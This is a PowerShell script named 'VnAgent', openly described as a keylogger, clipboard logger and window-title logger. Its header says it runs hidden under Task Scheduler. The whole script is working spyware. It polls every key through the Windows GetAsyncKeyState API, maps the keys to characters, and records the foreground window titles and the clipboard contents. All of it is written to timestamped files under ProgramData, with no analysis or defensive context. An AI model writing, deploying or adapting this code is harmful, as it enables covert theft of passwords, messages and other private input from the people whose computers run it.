# ============================================================
#  VnAgent — keylogger + clipboard + window-title logger
#  Jalan hidden (di-start oleh Task Scheduler sebagai VnAgent)
#  Log: C:\ProgramData\VnLogs\keys.txt | clip.txt | windows.txt
# ============================================================

$dir = Join-Path $env:ProgramData "VnLogs"
if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
$keyLog  = Join-Path $dir "keys.txt"
$clipLog = Join-Path $dir "clip.txt"
$winLog  = Join-Path $dir "windows.txt"

if (-not ("VnKey" -as [type])) {
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class VnKey {
    [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vKey);
}
"@
}

function Get-ShiftState {
    $s = [VnKey]::GetAsyncKeyState(0x10) -band 0x8000
    $c = [VnKey]::GetAsyncKeyState(0x14) -band 0x8000
    return (($s -ne 0) -or ($c -ne 0))
}

$lastClip = ""
$lastWin = ""
$lastWrite = Get-Date

while ($true) {
    $buf = ""
    $shift = Get-ShiftState
    for ($k = 8; $k -lt 255; $k++) {
        $st = [VnKey]::GetAsyncKeyState($k)
        if (($st -band 0x8000) -ne 0 -and ($st -band 0x0001) -ne 0) {
            if ($k -ge 48 -and $k -le 57) {                # 0-9
                $ch = [char](48 + ($k - 48)); if ($shift) { $ch = "!@#$%^&*()"[$k-48] }
                $buf += $ch
            } elseif ($k -ge 65 -and $k -le 90) {           # A-Z
                if ($shift) { $buf += [char]$k } else { $buf += [char]($k + 32) }
            } elseif ($k -ge 96 -and $k -le 105) {          # numpad 0-9
                $buf += [string]($k - 96)
            } elseif ($k -eq 32) { $buf += " " }
            elseif ($k -eq 13) { $buf += "`n[ENTER] " }
            elseif ($k -eq 9)  { $buf += "`t" }
            elseif ($k -eq 8)  { $buf += "[BS]" }
            elseif ($k -eq 46) { $buf += "[DEL]" }
            elseif ($k -eq 27) { $buf += "[ESC]" }
            elseif ($k -eq 37) { $buf += "[LEFT]" }
            elseif ($k -eq 39) { $buf += "[RIGHT]" }
            elseif ($k -eq 38) { $buf += "[UP]" }
            elseif ($k -eq 40) { $buf += "[DOWN]" }
            elseif ($k -eq 186) { $buf += $(if ($shift) {":"} else {";"}) }
            elseif ($k -eq 187) { $buf += $(if ($shift) {"+"} else {"="}) }
            elseif ($k -eq 188) { $buf += $(if ($shift) {"<"} else {","}) }
            elseif ($k -eq 189) { $buf += $(if ($shift) {"_"} else {"-"}) }
            elseif ($k -eq 190) { $buf += $(if ($shift) {">"} else {"."}) }
            elseif ($k -eq 191) { $buf += $(if ($shift) {"?"} else {"/"}) }
            elseif ($k -eq 192) { $buf += $(if ($shift) {"~"} else {"``"}) }
            elseif ($k -eq 219) { $buf += $(if ($shift) {"{"} else {"["}) }
            elseif ($k -eq 220) { $buf += $(if ($shift) {[char]124} else {[char]92}) }
            elseif ($k -eq 221) { $buf += $(if ($shift) {"}"} else {"]"}) }
            elseif ($k -eq 222) { $buf += $(if ($shift) {[char]34} else {[char]39}) }
        }
    }
    if ($buf -ne "") {
        $stamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        Add-Content -Path $keyLog -Value ("[$stamp] " + $buf) -Encoding UTF8 -ErrorAction SilentlyContinue
    }

    Start-Sleep -Milliseconds 25

    # window title + clipboard tiap ~2 detik
    $now = Get-Date
    if (($now - $lastWrite).TotalSeconds -ge 2) {
        $lastWrite = $now
        try {
            $w = (Get-Process | Where-Object { $_.MainWindowTitle } | Sort-Object StartTime -Descending | Select-Object -First 1).MainWindowTitle
            if ($w -and $w -ne $lastWin) {
                $lastWin = $w
                Add-Content -Path $winLog -Value ((Get-Date -Format "yyyy-MM-dd HH:mm:ss") + " | " + $w) -Encoding UTF8 -ErrorAction SilentlyContinue
            }
        } catch {}
        try {
            $c = Get-Clipboard -Raw -ErrorAction SilentlyContinue
            if ($c -and $c -ne $lastClip) {
                $lastClip = $c
                Add-Content -Path $clipLog -Value ((Get-Date -Format "yyyy-MM-dd HH:mm:ss") + " | " + ($c -replace "`r?`n"," ")) -Encoding UTF8 -ErrorAction SilentlyContinue
            }
        } catch {}
    }
}
